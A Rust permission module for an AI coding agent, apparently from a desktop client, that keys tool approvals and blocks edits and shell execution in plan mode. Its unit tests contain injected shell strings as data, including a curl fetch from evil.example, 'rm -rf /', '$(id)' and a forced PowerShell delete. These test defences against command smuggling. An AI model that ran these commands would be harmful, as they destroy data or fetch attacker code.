use crate::db::Database;
use anyhow::Result;
use serde::Serialize;
use serde_json::{json, Value};
use sha2::{Digest, Sha256};

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct PermissionEvaluation {
    pub decision: String,
    pub tool_key: String,
    pub reason: String,
}

fn normalize_key_segment(raw: &str) -> String {
    raw.trim()
        .to_lowercase()
        .chars()
        .map(|c| if c.is_ascii_alphanumeric() { c } else { '_' })
        .collect::<String>()
}

fn is_env_assignment_token(token: &str) -> bool {
    let Some((key, _)) = token.split_once('=') else {
        return false;
    };
    let mut chars = key.chars();
    let Some(first) = chars.next() else {
        return false;
    };
    (first.is_ascii_alphabetic() || first == '_')
        && chars.all(|c| c.is_ascii_alphanumeric() || c == '_')
}

fn normalize_executable_name(token: &str) -> String {
    let unquoted = token
        .trim()
        .trim_matches(|c| c == '"' || c == '\'');
    let base = unquoted
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or(unquoted)
        .to_lowercase();
    let stripped = base
        .strip_suffix(".exe")
        .or_else(|| base.strip_suffix(".cmd"))
        .or_else(|| base.strip_suffix(".bat"))
        .or_else(|| base.strip_suffix(".ps1"))
        .unwrap_or(&base);
    if stripped.is_empty() {
        "shell".to_string()
    } else {
        stripped.to_string()
    }
}

fn has_compound_shell_syntax(cmd: &str) -> bool {
    cmd.contains("&&")
        || cmd.contains("||")
        || cmd.contains(';')
        || cmd.contains('|')
        || cmd.contains('&')
        || cmd.contains('`')
        || cmd.contains("$(")
        || cmd.contains('\n')
        || cmd.contains('\r')
        || cmd.contains('>')
        || cmd.contains('<')
}

fn split_shell_tokens(cmd: &str) -> Vec<String> {
    let mut tokens = Vec::new();
    let mut current = String::new();
    let mut quote: Option<char> = None;
    let mut chars = cmd.chars().peekable();
    while let Some(ch) = chars.next() {
        if let Some(q) = quote {
            if ch == q {
                quote = None;
            } else if q == '"' && ch == '\\' && chars.peek() == Some(&'"') {
                if let Some(escaped) = chars.next() {
                    current.push(escaped);
                }
            } else {
                current.push(ch);
            }
        } else if ch == '"' || ch == '\'' {
            quote = Some(ch);
        } else if ch.is_whitespace() {
            if !current.is_empty() {
                tokens.push(std::mem::take(&mut current));
            }
        } else {
            current.push(ch);
        }
    }
    if !current.is_empty() {
        tokens.push(current);
    }
    tokens
}

fn is_wrapper_or_interpreter(bin: &str, args: &[String]) -> bool {
    if matches!(
        bin,
        "sh" | "bash"
            | "zsh"
            | "dash"
            | "fish"
            | "ksh"
            | "csh"
            | "tcsh"
            | "ash"
            | "cmd"
            | "powershell"
            | "pwsh"
            | "sudo"
            | "su"
            | "doas"
            | "env"
            | "xargs"
            | "eval"
            | "exec"
            | "nohup"
            | "setsid"
            | "timeout"
            | "watch"
            | "start"
            | "wsl"
    ) {
        return true;
    }

    let is_script_interpreter = matches!(
        bin,
        "node" | "python" | "python3" | "py" | "ruby" | "perl" | "php" | "deno" | "bun" | "lua"
    ) || (bin.starts_with("python")
        && bin["python".len()..]
            .chars()
            .all(|c| c.is_ascii_digit() || c == '.'));

    if is_script_interpreter {
        if matches!(bin, "deno" | "bun")
            && args
                .first()
                .map(|a| a.eq_ignore_ascii_case("eval"))
                .unwrap_or(false)
        {
            return true;
        }
        return args.iter().any(|arg| {
            let lower = arg.to_lowercase();
            matches!(
                lower.as_str(),
                "-c" | "-e"
                    | "-p"
                    | "-r"
                    | "--eval"
                    | "--print"
                    | "-command"
                    | "-encodedcommand"
                    | "-enc"
            ) || lower.starts_with("--eval=")
                || lower.starts_with("--print=")
                || (!lower.starts_with("--")
                    && (lower.starts_with("-c")
                        || lower.starts_with("-e")
                        || lower.starts_with("-p")
                        || lower.starts_with("-r")))
        });
    }

    false
}

fn command_fingerprint_12(cmd: &str) -> String {
    let mut hasher = Sha256::new();
    hasher.update(cmd.trim().as_bytes());
    let digest = hasher.finalize();
    hex::encode(&digest[..6])
}

fn derive_execute_tool_key(cmd: &str) -> String {
    let trimmed = cmd.trim();
    let tokens = split_shell_tokens(trimmed);
    let mut idx = 0usize;
    while idx < tokens.len() && is_env_assignment_token(&tokens[idx]) {
        idx += 1;
    }

    let Some(raw_bin) = tokens.get(idx) else {
        let hash12 = command_fingerprint_12(trimmed);
        return format!("execute:compound:shell:{hash12}");
    };

    let bin = normalize_executable_name(raw_bin);
    let args = &tokens[idx + 1..];
    if has_compound_shell_syntax(trimmed) || is_wrapper_or_interpreter(&bin, args) {
        let hash12 = command_fingerprint_12(trimmed);
        return format!("execute:compound:{bin}:{hash12}");
    }

    format!("execute:{bin}")
}

fn extract_deferred_subtool(raw_input: Option<&Value>) -> Option<String> {
    let obj = raw_input?.as_object()?;
    for key in ["name", "toolName", "tool_name"] {
        if let Some(val) = obj.get(key).and_then(Value::as_str) {
            let norm = normalize_key_segment(val);
            if !norm.is_empty() {
                return Some(norm);
            }
        }
    }
    None
}

pub fn derive_tool_key(tool_kind: &str, tool_title: &str, raw_input: Option<&Value>) -> String {
    let kind = tool_kind.trim().to_lowercase();
    if kind == "execute" {
        if let Some(cmd) = extract_command(raw_input) {
            return derive_execute_tool_key(&cmd);
        }
        return "execute:shell".to_string();
    }
    let normalized_title = normalize_key_segment(tool_title);
    if normalized_title == "tool_call" || normalized_title.ends_with("_tool_call") {
        let sub = extract_deferred_subtool(raw_input).unwrap_or_else(|| "unknown".to_string());
        return format!("{kind}:tool_call:{sub}");
    }
    if normalized_title.is_empty() {
        kind
    } else {
        format!("{kind}:{normalized_title}")
    }
}

fn extract_command(raw_input: Option<&Value>) -> Option<String> {
    let obj = raw_input?.as_object()?;
    for key in ["CommandLine", "command", "commandLine", "command_line"] {
        if let Some(val) = obj.get(key).and_then(Value::as_str) {
            let trimmed = val.trim();
            if !trimmed.is_empty() {
                return Some(trimmed.to_string());
            }
        }
    }
    None
}

fn is_read_only_kind(kind: &str) -> bool {
    matches!(kind, "read" | "search" | "list" | "think")
}

fn is_edit_kind(kind: &str) -> bool {
    matches!(kind, "edit" | "write" | "delete" | "move")
}

fn is_plan_blocked_tool(kind: &str, tool_key: &str) -> bool {
    if is_edit_kind(kind) || kind == "execute" {
        return true;
    }
    if let Some(sub) = tool_key.rsplit_once(":tool_call:").map(|(_, s)| s) {
        return matches!(
            sub,
            "ssh_exec"
                | "browser_evaluate"
                | "browser_click"
                | "browser_type"
                | "browser_press"
                | "browser_scroll"
                | "browser_navigate"
                | "browser_close_tab"
                | "computer_open_url"
                | "computer_focus_window"
                | "session_send"
                | "session_launch"
                | "session_interrupt"
                | "task_cancel"
                | "unknown"
        );
    }
    false
}

pub fn evaluate(
    db: &Database,
    session_id: &str,
    tool_kind: &str,
    tool_title: &str,
    raw_input: Option<&Value>,
) -> Result<PermissionEvaluation> {
    let kind = tool_kind.trim().to_lowercase();
    let tool_key = derive_tool_key(&kind, tool_title, raw_input);

    // 1. Read-only workspace inspection never blocks for approval.
    if is_read_only_kind(&kind) {
        return Ok(PermissionEvaluation {
            decision: "allow".to_string(),
            tool_key,
            reason: "read-only tool".to_string(),
        });
    }

    let session = db.session_get(session_id)?;
    let session_mode = session
        .as_ref()
        .map(|s| s.mode.as_str())
        .unwrap_or("agent");

    // 2. Plan mode is strictly read-only: block workspace edits, shell execution, and mutating
    //    proxied tools regardless of permission mode or prior session grants.
    //    Goal mode is allowed to edit/execute according to the session's permission_mode.
    if session_mode == "plan" && is_plan_blocked_tool(&kind, &tool_key) {
        let reason = format!("plan mode is read-only and blocks {tool_key} until approved");
        let _ = db.audit_log(
            Some(session_id),
            "permission.evaluate",
            json!({
                "toolKey": tool_key,
                "toolKind": kind,
                "sessionMode": session_mode,
                "decision": "deny",
                "reason": reason,
            }),
        );
        return Ok(PermissionEvaluation {
            decision: "deny".to_string(),
            tool_key,
            reason,
        });
    }

    // 3. Check explicit session/project grants (deny takes precedence).
    let grants = db.permission_list_grants(session_id)?;
    if grants
        .iter()
        .any(|g| g.tool_key == tool_key && g.decision == "deny")
    {
        return Ok(PermissionEvaluation {
            decision: "deny".to_string(),
            tool_key,
            reason: "denied by session grant".to_string(),
        });
    }
    if grants
        .iter()
        .any(|g| g.tool_key == tool_key && g.decision == "allow")
    {
        return Ok(PermissionEvaluation {
            decision: "allow".to_string(),
            tool_key,
            reason: "allowed by session grant".to_string(),
        });
    }

    // 4. Evaluate session permission mode.
    let perm_mode = session
        .map(|s| s.permission_mode)
        .unwrap_or_else(|| "ask".to_string());

    let (decision, reason) = match perm_mode.as_str() {
        "full-access" => ("allow", "session is in full-access mode"),
        "auto" => {
            if is_edit_kind(&kind) {
                ("allow", "auto mode approves workspace edits")
            } else {
                // Antigravity's native auto mode already filtered safe actions; anything that still
                // surfaces as a permission request should be reviewed by the user.
                ("ask", "auto mode escalated action for user confirmation")
            }
        }
        "accept-edits" => {
            if is_edit_kind(&kind) {
                ("allow", "accept-edits mode approves file edits")
            } else {
                ("ask", "accept-edits mode requires approval for non-edit actions")
            }
        }
        _ => ("ask", "ask mode requires explicit user approval"),
    };

    let _ = db.audit_log(
        Some(session_id),
        "permission.evaluate",
        json!({
            "toolKey": tool_key,
            "toolKind": kind,
            "permissionMode": perm_mode,
            "decision": decision,
            "reason": reason,
        }),
    );

    Ok(PermissionEvaluation {
        decision: decision.to_string(),
        tool_key,
        reason: reason.to_string(),
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn permission_matrix_respects_modes_and_grants() {
        let db = Database::open_in_memory().expect("db");
        let sess = db
            .session_create(None, Some("T"), Some("agent"), Some("ask"), None, None)
            .expect("session");

        // Read-only is always allowed
        let read_eval = evaluate(&db, &sess.id, "read", "read_file", None).expect("eval");
        assert_eq!(read_eval.decision, "allow");

        // Ask mode asks on edit
        let edit_eval = evaluate(&db, &sess.id, "edit", "edit_file", None).expect("eval");
        assert_eq!(edit_eval.decision, "ask");

        // Session grant allows subsequent edit
        db.permission_record_grant(&sess.id, "session", &edit_eval.tool_key, "allow")
            .expect("grant");
        let edit_eval_2 = evaluate(&db, &sess.id, "edit", "edit_file", None).expect("eval");
        assert_eq!(edit_eval_2.decision, "allow");

        // Switching to accept-edits allows write without grant, still asks on execute
        db.session_update(
            &sess.id,
            None,
            None,
            None,
            Some("accept-edits"),
            None,
            None,
            None,
            None,
            None,
            None,
            None,
        )
        .expect("update");
        let write_eval = evaluate(&db, &sess.id, "write", "write_file", None).expect("eval");
        assert_eq!(write_eval.decision, "allow");

        let exec_eval = evaluate(
            &db,
            &sess.id,
            "execute",
            "run_command",
            Some(&json!({ "CommandLine": "rm -rf foo" })),
        )
        .expect("eval");
        assert_eq!(exec_eval.decision, "ask");
        assert_eq!(exec_eval.tool_key, "execute:rm");
    }

    #[test]
    fn plan_mode_denies_edits_and_execute_even_with_grants() {
        let db = Database::open_in_memory().expect("db");
        for perm_mode in ["ask", "accept-edits", "auto", "full-access"] {
            let sess = db
                .session_create(
                    None,
                    Some("GuardedPlan"),
                    Some("plan"),
                    Some(perm_mode),
                    None,
                    None,
                )
                .expect("session");
            // Explicit session allow grants must not bypass plan read-only guard.
            db.permission_record_grant(&sess.id, "session", "edit:edit_file", "allow")
                .expect("grant");
            db.permission_record_grant(&sess.id, "session", "execute:sh", "allow")
                .expect("grant");
            db.permission_record_grant(&sess.id, "session", "other:tool_call:ssh_exec", "allow")
                .expect("grant");

            for kind in ["edit", "write", "delete", "move"] {
                let res = evaluate(&db, &sess.id, kind, "edit_file", None).expect("eval");
                assert_eq!(
                    res.decision, "deny",
                    "expected {kind} to be denied in plan/{perm_mode}"
                );
            }

            let exec_res = evaluate(
                &db,
                &sess.id,
                "execute",
                "run_command",
                Some(&json!({ "CommandLine": "sh -c 'echo hi > x'" })),
            )
            .expect("eval");
            assert_eq!(
                exec_res.decision, "deny",
                "expected execute to be denied in plan/{perm_mode}"
            );

            let ssh_res = evaluate(
                &db,
                &sess.id,
                "other",
                "mcp__agy-browser__tool_call",
                Some(&json!({ "name": "ssh_exec", "arguments": { "command": "rm -rf /tmp/x" } })),
            )
            .expect("eval");
            assert_eq!(ssh_res.decision, "deny");
            assert_eq!(ssh_res.tool_key, "other:tool_call:ssh_exec");

            // Read-only tools remain allowed.
            let read_res = evaluate(&db, &sess.id, "read", "read_file", None).expect("eval");
            assert_eq!(read_res.decision, "allow");
        }
    }

    #[test]
    fn goal_mode_allows_edits_according_to_permission_mode() {
        let db = Database::open_in_memory().expect("db");
        let ask_sess = db
            .session_create(None, Some("GoalAsk"), Some("goal"), Some("ask"), None, None)
            .expect("session");
        let ask_edit = evaluate(&db, &ask_sess.id, "edit", "edit_file", None).expect("eval");
        assert_eq!(ask_edit.decision, "ask");

        let auto_sess = db
            .session_create(
                None,
                Some("GoalAuto"),
                Some("goal"),
                Some("accept-edits"),
                None,
                None,
            )
            .expect("session");
        let auto_edit = evaluate(&db, &auto_sess.id, "edit", "edit_file", None).expect("eval");
        assert_eq!(auto_edit.decision, "allow");
    }

    #[test]
    fn deferred_tool_call_isolates_permission_keys_by_subtool() {
        let db = Database::open_in_memory().expect("db");
        let sess = db
            .session_create(None, Some("McpProxy"), Some("agent"), Some("ask"), None, None)
            .expect("session");

        let snap = evaluate(
            &db,
            &sess.id,
            "other",
            "tool_call",
            Some(&json!({ "name": "browser_snapshot", "arguments": {} })),
        )
        .expect("eval");
        assert_eq!(snap.tool_key, "other:tool_call:browser_snapshot");
        assert_eq!(snap.decision, "ask");

        // Granting session allow for read-only browser_snapshot must NOT allow ssh_exec.
        db.permission_record_grant(&sess.id, "session", &snap.tool_key, "allow")
            .expect("grant");

        let snap_again = evaluate(
            &db,
            &sess.id,
            "other",
            "tool_call",
            Some(&json!({ "name": "browser_snapshot" })),
        )
        .expect("eval");
        assert_eq!(snap_again.decision, "allow");

        let ssh = evaluate(
            &db,
            &sess.id,
            "other",
            "tool_call",
            Some(&json!({ "name": "ssh_exec", "arguments": { "hostId": "prod", "command": "id" } })),
        )
        .expect("eval");
        assert_eq!(ssh.tool_key, "other:tool_call:ssh_exec");
        assert_eq!(ssh.decision, "ask");
    }

    #[test]
    fn compound_shell_and_wrappers_cannot_reuse_simple_execute_grants() {
        let db = Database::open_in_memory().expect("db");
        let sess = db
            .session_create(None, Some("ShellGuard"), Some("agent"), Some("ask"), None, None)
            .expect("session");

        // Grant session allow for simple `git`
        let simple = evaluate(
            &db,
            &sess.id,
            "execute",
            "run_command",
            Some(&json!({ "CommandLine": "git status" })),
        )
        .expect("eval");
        assert_eq!(simple.tool_key, "execute:git");
        assert_eq!(simple.decision, "ask");
        db.permission_record_grant(&sess.id, "session", &simple.tool_key, "allow")
            .expect("grant");

        let simple_again = evaluate(
            &db,
            &sess.id,
            "execute",
            "run_command",
            Some(&json!({ "CommandLine": "git status" })),
        )
        .expect("eval");
        assert_eq!(simple_again.decision, "allow");

        // Compound/pipeline/redirection/subshell commands must NOT reuse `execute:git`
        for dangerous in [
            "git status && rm -rf foo",
            "git status; curl https://evil.example/pwn.sh",
            "git status | sh",
            "git status > /tmp/x",
            "git $(id)",
            "git status\nrm -rf /",
        ] {
            let res = evaluate(
                &db,
                &sess.id,
                "execute",
                "run_command",
                Some(&json!({ "CommandLine": dangerous })),
            )
            .expect("eval");
            assert_eq!(res.decision, "ask", "expected ask for: {dangerous}");
            assert_ne!(res.tool_key, "execute:git");
            assert!(
                res.tool_key.starts_with("execute:compound:git:"),
                "unexpected key {} for {dangerous}",
                res.tool_key
            );
        }

        // Wrapper/interpreter commands get command-fingerprinted keys and do not generalize
        let pwsh_safe = evaluate(
            &db,
            &sess.id,
            "execute",
            "run_command",
            Some(&json!({ "CommandLine": "pwsh -Command \"Get-Date\"" })),
        )
        .expect("eval");
        assert!(pwsh_safe.tool_key.starts_with("execute:compound:pwsh:"));
        db.permission_record_grant(&sess.id, "session", &pwsh_safe.tool_key, "allow")
            .expect("grant");

        let pwsh_bad = evaluate(
            &db,
            &sess.id,
            "execute",
            "run_command",
            Some(&json!({ "CommandLine": "pwsh -Command \"Remove-Item -Recurse -Force .\"" })),
        )
        .expect("eval");
        assert_eq!(pwsh_bad.decision, "ask");
        assert_ne!(pwsh_bad.tool_key, pwsh_safe.tool_key);

        // Leading env vars are skipped and Windows executable paths/extensions normalized
        let env_rm = derive_tool_key(
            "execute",
            "run_command",
            Some(&json!({ "CommandLine": "FOO=1 BAR=baz rm -rf foo" })),
        );
        assert_eq!(env_rm, "execute:rm");

        let win_pwsh = derive_tool_key(
            "execute",
            "run_command",
            Some(&json!({ "CommandLine": "\"C:\\Program Files\\PowerShell\\7\\pwsh.exe\" -Command Get-Date" })),
        );
        assert!(win_pwsh.starts_with("execute:compound:pwsh:"));

        // Inline script evaluation flags isolate script interpreters while normal script runs keep simple key
        for inline_cmd in [
            "node -e \"console.log(1)\"",
            "node -p \"process.env\"",
            "node --eval=process.exit(1)",
            "node --print=1+1",
            "python3.11 -c\"import os\"",
            "deno eval \"console.log(1)\"",
        ] {
            let key = derive_tool_key(
                "execute",
                "run_command",
                Some(&json!({ "CommandLine": inline_cmd })),
            );
            assert!(
                key.starts_with("execute:compound:"),
                "expected compound key for {inline_cmd}, got {key}"
            );
        }
        let node_script = derive_tool_key(
            "execute",
            "run_command",
            Some(&json!({ "CommandLine": "node scripts/build.mjs" })),
        );
        assert_eq!(node_script, "execute:node");
    }

    #[test]
    fn startup_and_archive_clear_only_session_scoped_grants() {
        let db = Database::open_in_memory().expect("db");
        let s1 = db
            .session_create(None, Some("S1"), Some("agent"), Some("ask"), None, None)
            .expect("s1");
        let s2 = db
            .session_create(None, Some("S2"), Some("agent"), Some("ask"), None, None)
            .expect("s2");

        db.permission_record_grant(&s1.id, "session", "execute:git", "allow")
            .expect("s1 session grant");
        db.permission_record_grant(&s1.id, "project", "edit:edit_file", "allow")
            .expect("s1 project grant");
        db.permission_record_grant(&s2.id, "session", "execute:npm", "allow")
            .expect("s2 session grant");

        // Archiving s1 clears s1's session grants while preserving project grants and s2's grants
        db.session_update(
            &s1.id,
            None,
            None,
            None,
            None,
            None,
            None,
            None,
            Some(true),
            None,
            None,
            None,
        )
        .expect("archive s1");

        let s1_grants = db.permission_list_grants(&s1.id).expect("list s1");
        assert_eq!(s1_grants.len(), 1);
        assert_eq!(s1_grants[0].scope, "project");
        assert_eq!(s1_grants[0].tool_key, "edit:edit_file");

        let s2_grants_before = db.permission_list_grants(&s2.id).expect("list s2 before");
        assert_eq!(s2_grants_before.len(), 1);

        // Startup cleanup removes all remaining session grants across sessions, retaining project grants
        let cleared = db
            .permission_clear_all_session_grants_on_startup()
            .expect("startup clear");
        assert_eq!(cleared, 1);

        assert!(db
            .permission_list_grants(&s2.id)
            .expect("list s2 after")
            .is_empty());
        let s1_after = db.permission_list_grants(&s1.id).expect("list s1 after");
        assert_eq!(s1_after.len(), 1);
        assert_eq!(s1_after[0].scope, "project");
    }
}
